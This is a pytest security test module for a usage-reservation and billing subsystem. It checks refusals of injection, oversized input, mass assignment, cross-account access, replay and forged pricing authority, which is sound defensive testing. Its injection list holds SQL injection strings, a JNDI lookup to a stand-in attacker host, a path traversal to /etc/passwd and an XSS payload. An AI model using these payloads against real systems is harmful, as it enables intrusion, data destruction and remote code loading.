"""What happens when the caller is hostile rather than merely wrong.

Five families, each a way a governed-usage subsystem is normally broken:

* **hostile payload** — injection-shaped and oversized values reaching a
  database, and physically impossible measurements reaching an amount;
* **mass assignment** — a field nobody defined arriving in a document, or a
  parameter that would let a caller set a server-owned column;
* **BOLA / IDOR** — one account acting on another account's reservation, and
  one account's usage counting against another's limits;
* **replay** — the same key, the same settlement and the same Owner correction
  arriving twice;
* **server-derived authority** — a caller trying to name its own package,
  price, limits or paid status.

Every test here asserts a REFUSAL or an inert outcome. None of them asserts
that something merely "does not crash": a subsystem that survives an attack by
accident is one refactor away from not surviving it.
"""

from __future__ import annotations

import inspect
import uuid

import pytest
import sqlalchemy as sa
from app.entitlements.contracts import EntitlementContractError, parse_document
from app.usage import binding as B
from app.usage import reservation as R
from app.usage.contracts import (
    ProviderUsage,
    ReservationState,
    UsageContractError,
    UsageRefusalCode,
    UsageRefused,
)
from app.usage.pricing import PricingContractError, parse_pricing_document
from app.usage.windows import compute_units_used

from .harness import (
    AMOUR,
    FLASH,
    POSTGRES_ONLY,
    PRODUCT,
    U10,
    WIDE,
    ZERO_MARGIN,
    args,
    authority_of,
    db_now,
    new_account,
    publish_variant,
)

pytestmark = POSTGRES_ONLY

#: Values that have historically ended a database rather than a request. They
#: are passed as ordinary parameters throughout, which is the point: the code
#: must be parameterising, not escaping.
INJECTION_STRINGS = [
    "'; DROP TABLE usage_reservations; --",
    "' OR '1'='1",
    "1; UPDATE usage_reservations SET reserved_micro_usd = 0; --",
    "${jndi:ldap://attacker.example/a}",
    "../../../../etc/passwd",
    "<script>alert(1)</script>",
    "\\x00\\x01\\x02",
]


def _settle(db, account, reservation_id, usage=U10, engine_id=FLASH):
    return R.settle(
        db,
        reservation_id=reservation_id,
        billing_account_id=account,
        usage=usage,
        engine_id=engine_id,
    )


# --------------------------------------------------------------- hostile input


@pytest.mark.parametrize("payload", INJECTION_STRINGS)
def test_injection_shaped_identifiers_are_inert(db, payload):
    """They are refused as unknown identities, and nothing is executed.

    A profile id is matched against the catalogue and an engine id against the
    reserve-time authorized set, so a hostile string cannot even reach the
    limits — but the assertion that matters is the second one: the tables are
    still there afterwards.
    """
    account = new_account()
    with pytest.raises(UsageRefused):
        R.reserve(db, **args(db, account, profile=payload))
    db.rollback()
    with pytest.raises(UsageRefused):
        R.reserve(db, **args(db, account, engine_id=payload))
    db.rollback()
    assert db.execute(sa.text("select count(*) from usage_reservations")).scalar_one() == 0
    assert db.execute(sa.text("select count(*) from pricing_policy_versions")).scalar_one() >= 1


@pytest.mark.parametrize("payload", INJECTION_STRINGS)
def test_an_injection_shaped_idempotency_key_is_stored_as_data(db, payload):
    """A key is opaque: it is compared, never interpolated."""
    account = new_account()
    outcome = R.reserve(db, **args(db, account, key=payload))
    db.commit()
    stored = db.execute(
        sa.text("select idempotency_key from usage_reservations where id = :i"),
        {"i": outcome.reservation_id},
    ).scalar_one()
    assert stored == payload
    # And it still behaves as a key: the same one replays rather than duplicating.
    replay = R.reserve(db, **args(db, account, key=payload))
    assert replay.replayed and replay.reservation_id == outcome.reservation_id
    db.commit()


def test_an_oversized_identifier_is_refused_by_the_contract_not_the_column(db):
    """Two failures, and only one of them is safe.

    Silent truncation is how two identities become one: ``idempotency_key`` is
    VARCHAR(128), and a 4 KiB key arriving as its own first 128 characters would
    collide with every other key sharing that prefix and replay somebody else's
    reservation. So it must be refused.

    But letting the COLUMN refuse it is the wrong refusal. A driver's constraint
    error quotes the failing statement's parameters, so the hostile value comes
    back inside the exception and lands in every log that catches it — measured
    here before this check existed: 149 characters of it echoed in a 2.6 KB
    message. The contract refuses first, and says only how long the value was.
    """
    account = new_account()
    hostile = "K" * 4096
    with pytest.raises(UsageRefused) as refusal:
        R.reserve(db, **args(db, account, key=hostile))
    db.rollback()

    assert refusal.value.code is UsageRefusalCode.IDENTIFIER_TOO_LONG
    assert refusal.value.context == {
        "field": "idempotency_key",
        "limit": 128,
        "length": 4096,
    }
    # Nothing reached the database, so nothing can have been truncated into it.
    assert (
        db.execute(
            sa.text("select count(*) from usage_reservations where billing_account_id = :a"),
            {"a": account},
        ).scalar_one()
        == 0
    )


def test_a_refused_oversized_value_is_never_echoed_back(db):
    """The refusal is evidence about a request, not a copy of it.

    An echo is not merely untidy. It puts attacker-controlled bytes into log
    aggregation, into error-tracking payloads and, if the refusal is ever
    serialized to a client, into a response — three places the value has no
    business reaching, and all of them downstream of code that was only trying
    to be helpful.
    """
    account = new_account()
    marker = "ZQX"
    hostile = marker * 2048
    with pytest.raises(UsageRefused) as refusal:
        R.reserve(db, **args(db, account, key=hostile))
    db.rollback()

    rendered = f"{refusal.value.detail} {refusal.value.context} {refusal.value!s}"
    assert marker * 4 not in rendered, "the refusal echoed the hostile value"
    assert len(rendered) < 400, "the refusal is bounded whatever the input size"
    assert "4096" not in rendered or "6144" in rendered  # only the length, as a number


@pytest.mark.parametrize(
    ("field", "kwargs"),
    [
        ("profile_id", {"profile": "p" * 300}),
        ("engine_id", {"engine_id": "e" * 300}),
        ("operation", {"operation": "o" * 300}),
        ("billing_account_id", {}),
        ("tenant_id", {"tenant_id": "t" * 300}),
        ("principal_user_id", {"principal_user_id": "u" * 300}),
        ("correlation_id", {}),
    ],
)
def test_every_caller_supplied_identifier_is_bounded(db, field, kwargs):
    """One oversized field guarded and the rest open is not a control."""
    account = new_account() if field != "billing_account_id" else "a" * 300
    call = args(db, account, **kwargs)
    if field == "correlation_id":
        call["correlation_id"] = "c" * 300
    with pytest.raises(UsageRefused) as refusal:
        R.reserve(db, **call)
    db.rollback()
    assert refusal.value.code is UsageRefusalCode.IDENTIFIER_TOO_LONG
    assert refusal.value.context["field"] == field


def test_an_empty_idempotency_key_is_refused(db):
    """Empty is not "no key" — it is one key every request in the account shares."""
    account = new_account()
    for blank in ("", "   "):
        # Set after the helper: `args` substitutes a generated key for a falsy
        # one, which is right for every other test and wrong for this one.
        call = {**args(db, account), "idempotency_key": blank}
        with pytest.raises(UsageRefused) as refusal:
            R.reserve(db, **call)
        db.rollback()
        assert refusal.value.code is UsageRefusalCode.IDENTIFIER_TOO_LONG


def test_an_oversized_adjustment_provenance_is_refused(db):
    """TEXT has no width to refuse it, so the contract does."""
    account = new_account()
    reserved = R.reserve(db, **args(db, account))
    db.commit()
    _settle(db, account, reserved.reservation_id)
    db.commit()
    with pytest.raises(UsageRefused) as refusal:
        R.adjust(
            db,
            reservation_id=reserved.reservation_id,
            billing_account_id=account,
            delta_compute_units=1,
            delta_micro_usd=0,
            provenance_ref="P" * 5000,
        )
    db.rollback()
    assert refusal.value.code is UsageRefusalCode.IDENTIFIER_TOO_LONG
    assert refusal.value.context["field"] == "provenance_ref"


@pytest.mark.parametrize(
    "field",
    [
        "cached_input_tokens",
        "uncached_input_tokens",
        "output_tokens",
        "reasoning_tokens",
        "image_units",
        "audio_units",
        "file_processing_units",
        "tool_calls",
        "agent_steps",
    ],
)
def test_negative_usage_is_refused_before_it_can_credit_an_account(field):
    """Negative consumption is a refund nobody authorised."""
    with pytest.raises(UsageContractError):
        ProviderUsage(**{field: -1})


@pytest.mark.parametrize("value", [True, False, 1.5, "10", None, [1]])
def test_non_integer_usage_is_refused_rather_than_coerced(value):
    """``bool`` is an ``int`` subclass — ``True`` would silently mean one token."""
    with pytest.raises(UsageContractError):
        ProviderUsage(output_tokens=value)


def test_usage_beyond_the_storable_range_is_refused(db):
    """Wrapping a BIGINT would understate what somebody owes."""
    with pytest.raises(UsageContractError):
        ProviderUsage(output_tokens=9_223_372_036_854_775_808)


def test_an_adjustment_cannot_carry_a_blank_or_whitespace_provenance(db):
    account = new_account()
    reserved = R.reserve(db, **args(db, account))
    db.commit()
    _settle(db, account, reserved.reservation_id)
    db.commit()
    for blank in ("", "   ", "\t\n"):
        with pytest.raises(UsageRefused):
            R.adjust(
                db,
                reservation_id=reserved.reservation_id,
                billing_account_id=account,
                delta_compute_units=1,
                delta_micro_usd=0,
                provenance_ref=blank,
            )
        db.rollback()


# ------------------------------------------------------------- mass assignment


def test_an_entitlement_document_refuses_a_field_nobody_defined():
    """``extra="forbid"`` is the control; this is what it is for.

    An unknown key in a stored or submitted document is a typo or an injection.
    Ignoring it would mean a limit that reads as configured and enforces
    nothing.
    """
    payload = WIDE.model_dump(mode="json")
    payload["max_units_override"] = 10**9
    with pytest.raises(EntitlementContractError):
        parse_document(payload)


def test_a_pricing_document_refuses_a_field_nobody_defined():
    payload = ZERO_MARGIN.model_dump(mode="json")
    payload["discount_percent"] = 100
    with pytest.raises(PricingContractError):
        parse_pricing_document(payload)


def test_reserve_exposes_no_parameter_for_a_server_owned_column(db):
    """The signature IS the mass-assignment boundary.

    Everything a caller may influence is a request fact. State, amounts,
    metering, the bound versions and the authorized engine set are all derived
    server-side, so there is no parameter to smuggle them through.
    """
    params = set(inspect.signature(R.reserve).parameters)
    forbidden = {
        "state",
        "reserved_compute_units",
        "reserved_micro_usd",
        "settled_compute_units",
        "settled_micro_usd",
        "overage_compute_units",
        "overage_micro_usd",
        "metering",
        "package_key",
        "entitlements",
        "pricing",
        "entitlement_version_id",
        "pricing_policy_id",
        "authorized_engine_ids",
        "binding_version",
        "created_at",
        "resolved_at",
        "request_fingerprint",
    }
    assert not params & forbidden


def test_a_forged_authority_object_cannot_widen_a_published_limit(db):
    """Hand-building the dataclass changes nothing: the rows are re-read.

    This is the whole reason ``verify_authority`` returns a re-derived object
    rather than validating the one it was given.
    """
    account = new_account()
    real = publish_variant(db, WIDE)
    forged = B.BoundAuthority(
        product_id=real.product_id,
        package_key=real.package_key,
        entitlement_version_id=real.entitlement_version_id,
        entitlement_version=real.entitlement_version,
        entitlements=WIDE.model_copy(
            update={
                "package_key": real.package_key,
                "compute_units": WIDE.compute_units.model_copy(update={"max_units": 999_999_999}),
                "concurrency": WIDE.concurrency.model_copy(update={"max_active_requests": 9_999}),
            }
        ),
        pricing_policy_id=real.pricing_policy_id,
        pricing_policy_version=real.pricing_policy_version,
        pricing=ZERO_MARGIN.model_copy(update={"compute_unit_micro_usd": 10_000_000}),
    )
    # WIDE allows 100 CU per day; each request costs 10. The eleventh is refused
    # by the PUBLISHED limit, not the forged one.
    granted = 0
    for _ in range(20):
        try:
            outcome = R.reserve(db, **args(db, account, authority=forged))
            db.commit()
            _settle(db, account, outcome.reservation_id)
            db.commit()
            granted += 1
        except UsageRefused as refusal:
            db.rollback()
            assert refusal.code is UsageRefusalCode.COMPUTE_UNIT_LIMIT
            break
    assert granted == 10, "the forged document widened a published allowance"


def test_a_forged_authority_cannot_point_at_another_products_version(db):
    """Refused at reserve, not left to fail at settlement.

    Verifying against the object's own product while writing the reservation
    with the caller's would produce a row no settlement could ever load —
    fail-closed, but only after a slot and an allowance had been spent.
    """
    account = new_account()
    real = publish_variant(db, WIDE)
    forged = B.BoundAuthority(
        product_id="some-other-product",
        package_key=real.package_key,
        entitlement_version_id=real.entitlement_version_id,
        entitlement_version=real.entitlement_version,
        entitlements=real.entitlements,
        pricing_policy_id=real.pricing_policy_id,
        pricing_policy_version=real.pricing_policy_version,
        pricing=real.pricing,
    )
    with pytest.raises(UsageRefused) as refusal:
        R.reserve(db, **args(db, account, authority=forged))
    db.rollback()
    assert refusal.value.operational_code == "authority_product_conflict"


# ----------------------------------------------------------------- BOLA / IDOR


@pytest.mark.parametrize("call", ["settle", "release", "fail", "adjust"])
def test_one_account_cannot_move_another_accounts_reservation(db, call):
    """A reservation id is not an authorization.

    The id is random, but ids leak — into logs, traces, support tickets and
    other tenants' error responses. Object-level authorization is what makes a
    leaked id useless.
    """
    victim, attacker = new_account(), new_account()
    reserved = R.reserve(db, **args(db, victim))
    db.commit()
    if call == "adjust":
        _settle(db, victim, reserved.reservation_id)
        db.commit()

    with pytest.raises(UsageRefused) as refusal:
        if call == "settle":
            _settle(db, attacker, reserved.reservation_id)
        elif call == "release":
            R.release(db, reservation_id=reserved.reservation_id, billing_account_id=attacker)
        elif call == "fail":
            R.fail(db, reservation_id=reserved.reservation_id, billing_account_id=attacker)
        else:
            R.adjust(
                db,
                reservation_id=reserved.reservation_id,
                billing_account_id=attacker,
                delta_compute_units=-5,
                delta_micro_usd=-5,
                provenance_ref="attacker/refund",
            )
    db.rollback()
    assert refusal.value.code is UsageRefusalCode.ILLEGAL_TRANSITION


def test_a_cross_account_refusal_is_indistinguishable_from_a_missing_one(db):
    """Otherwise the id space becomes an existence oracle.

    A different message, code or context for "exists but is not yours" would
    confirm which reservation ids are real, which is exactly what an enumerator
    needs.
    """
    victim, attacker = new_account(), new_account()
    reserved = R.reserve(db, **args(db, victim))
    db.commit()

    with pytest.raises(UsageRefused) as theirs:
        _settle(db, attacker, reserved.reservation_id)
    db.rollback()
    with pytest.raises(UsageRefused) as nothing:
        _settle(db, attacker, f"res_{uuid.uuid4().hex}")
    db.rollback()

    assert theirs.value.code is nothing.value.code
    assert theirs.value.detail == nothing.value.detail
    assert theirs.value.context == nothing.value.context


def test_the_victims_reservation_is_untouched_by_the_attempt(db):
    victim, attacker = new_account(), new_account()
    reserved = R.reserve(db, **args(db, victim))
    db.commit()
    with pytest.raises(UsageRefused):
        R.release(db, reservation_id=reserved.reservation_id, billing_account_id=attacker)
    db.rollback()
    row = db.execute(
        sa.text("select state, billing_account_id from usage_reservations where id = :i"),
        {"i": reserved.reservation_id},
    ).one()
    assert row.state == ReservationState.RESERVED.value
    assert row.billing_account_id == victim
    assert (
        db.execute(
            sa.text("select count(*) from usage_ledger_events where reservation_id = :i"),
            {"i": reserved.reservation_id},
        ).scalar_one()
        == 1
    ), "a refused cross-account attempt must leave no ledger evidence of its own"


def test_one_accounts_usage_never_draws_down_anothers_window(db):
    spender, bystander = new_account(), new_account()
    for _ in range(3):
        outcome = R.reserve(db, **args(db, spender))
        db.commit()
        _settle(db, spender, outcome.reservation_id)
        db.commit()
    now = db_now(db)
    assert (
        compute_units_used(
            db,
            billing_account_id=spender,
            product_id=PRODUCT,
            now=now,
            window_seconds=86400,
        )
        == 30
    )
    assert (
        compute_units_used(
            db,
            billing_account_id=bystander,
            product_id=PRODUCT,
            now=now,
            window_seconds=86400,
        )
        == 0
    )


def test_the_same_idempotency_key_in_two_accounts_stays_two_reservations(db):
    """The key is scoped to the account. Sharing one must not share a result."""
    first, second = new_account(), new_account()
    key = f"shared-{uuid.uuid4().hex}"
    a = R.reserve(db, **args(db, first, key=key))
    db.commit()
    b = R.reserve(db, **args(db, second, key=key))
    db.commit()
    assert a.reservation_id != b.reservation_id
    assert not b.replayed
    owners = (
        db.execute(
            sa.text(
                "select billing_account_id from usage_reservations where id in (:a, :b)"
                " order by billing_account_id"
            ),
            {"a": a.reservation_id, "b": b.reservation_id},
        )
        .scalars()
        .all()
    )
    assert sorted(owners) == sorted([first, second])


# ---------------------------------------------------------------------- replay


def test_a_replayed_reserve_never_takes_a_second_slot(db):
    account = new_account()
    key = f"k-{uuid.uuid4().hex}"
    first = R.reserve(db, **args(db, account, key=key))
    db.commit()
    for _ in range(5):
        again = R.reserve(db, **args(db, account, key=key))
        db.commit()
        assert again.replayed and again.reservation_id == first.reservation_id
    assert (
        db.execute(
            sa.text("select count(*) from usage_reservations where billing_account_id = :a"),
            {"a": account},
        ).scalar_one()
        == 1
    )


def test_a_replayed_settlement_never_charges_twice(db):
    account = new_account()
    reserved = R.reserve(db, **args(db, account))
    db.commit()
    first = _settle(db, account, reserved.reservation_id)
    db.commit()
    for _ in range(4):
        again = _settle(db, account, reserved.reservation_id)
        db.commit()
        assert again.replayed
        assert again.compute_units == first.compute_units
    events = db.execute(
        sa.text(
            "select count(*) from usage_ledger_events"
            " where reservation_id = :r and event_type = 'settled'"
        ),
        {"r": reserved.reservation_id},
    ).scalar_one()
    assert events == 1


def test_a_replayed_adjustment_corrects_once_not_twice(db):
    """An Owner approval applied twice is a double correction.

    An adjustment has no idempotency key of its own, but it does cite the
    approval that authorised it — so that reference is the natural key, and a
    retried Admin request replays rather than compounds.
    """
    account = new_account()
    reserved = R.reserve(db, **args(db, account))
    db.commit()
    settled = _settle(db, account, reserved.reservation_id)
    db.commit()

    outcomes = []
    for _ in range(3):
        outcomes.append(
            R.adjust(
                db,
                reservation_id=reserved.reservation_id,
                billing_account_id=account,
                delta_compute_units=3,
                delta_micro_usd=30,
                provenance_ref="owner/approval-42",
            )
        )
        db.commit()
    assert outcomes[0].compute_units == settled.compute_units + 3
    assert [o.compute_units for o in outcomes] == [outcomes[0].compute_units] * 3
    assert [o.replayed for o in outcomes] == [False, True, True]
    assert (
        db.execute(
            sa.text(
                "select count(*) from usage_ledger_events"
                " where reservation_id = :r and event_type = 'adjusted'"
            ),
            {"r": reserved.reservation_id},
        ).scalar_one()
        == 1
    )
    ledger_cu, ledger_cost, row_cu, row_cost = R.reconcile(db, reserved.reservation_id)
    assert (ledger_cu, ledger_cost) == (row_cu, row_cost)


def test_a_second_distinct_approval_still_applies(db):
    """Replay protection must not become "corrections are one-shot"."""
    account = new_account()
    reserved = R.reserve(db, **args(db, account))
    db.commit()
    settled = _settle(db, account, reserved.reservation_id)
    db.commit()
    for ref in ("owner/approval-1", "owner/approval-2"):
        R.adjust(
            db,
            reservation_id=reserved.reservation_id,
            billing_account_id=account,
            delta_compute_units=1,
            delta_micro_usd=1,
            provenance_ref=ref,
        )
        db.commit()
    final = db.execute(
        sa.text("select settled_compute_units from usage_reservations where id = :i"),
        {"i": reserved.reservation_id},
    ).scalar_one()
    assert final == settled.compute_units + 2


# ------------------------------------------------------- server-derived authority


def test_the_reservation_records_the_bound_rows_not_the_supplied_object(db):
    account = new_account()
    real = publish_variant(db, WIDE)
    outcome = R.reserve(db, **args(db, account, authority=real))
    db.commit()
    row = db.execute(
        sa.text(
            "select package_key, entitlement_version_id, pricing_policy_id,"
            " pricing_policy_version, metering, request_fingerprint"
            " from usage_reservations where id = :i"
        ),
        {"i": outcome.reservation_id},
    ).one()
    assert row.entitlement_version_id == real.entitlement_version_id
    assert row.package_key == real.package_key
    assert row.pricing_policy_id == real.pricing_policy_id
    assert row.pricing_policy_version == real.pricing_policy_version
    assert row.metering == "metered"
    assert row.request_fingerprint, "a reserve request is fingerprinted"


def test_a_caller_cannot_declare_itself_paid(db):
    """There is no parameter for it, and no path from a request to one.

    The only thing that grants a paid package is a subscription row carrying a
    server-written ``payment_verified_at``. This asserts the negative space:
    nothing on the usage path accepts a package, plan, price or paid flag.
    """
    reserve_params = set(inspect.signature(R.reserve).parameters)
    assert not reserve_params & {
        "paid",
        "is_paid",
        "plan",
        "plan_id",
        "package",
        "package_key",
        "price",
        "subscription_id",
        "entitlements",
    }
    resolve_params = set(inspect.signature(B.resolve_authority).parameters)
    assert resolve_params == {"db", "billing_account_id", "product_id", "now"}


def test_an_unentitled_tier_is_refused_however_the_request_is_shaped(db):
    """Free v2 denies unlisted profiles; naming one does not change that."""
    account = new_account()
    free = authority_of(db, "suite_narrow")
    for profile in ("pirouz.v30", "homa.v09", "definitely.not.a.tier", AMOUR.upper()):
        with pytest.raises(UsageRefused) as refusal:
            R.reserve(db, **args(db, account, profile=profile, authority=free))
        db.rollback()
        assert refusal.value.code is UsageRefusalCode.PROFILE_NOT_ENTITLED


def test_no_refusal_on_this_path_leaks_another_accounts_data(db):
    """Refusal context is limits and instants — never somebody else's numbers."""
    victim, attacker = new_account(), new_account()
    reserved = R.reserve(db, **args(db, victim))
    db.commit()
    with pytest.raises(UsageRefused) as refusal:
        _settle(db, attacker, reserved.reservation_id)
    db.rollback()
    blob = f"{refusal.value.detail} {refusal.value.context}"
    assert victim not in blob
    assert reserved.reservation_id not in blob
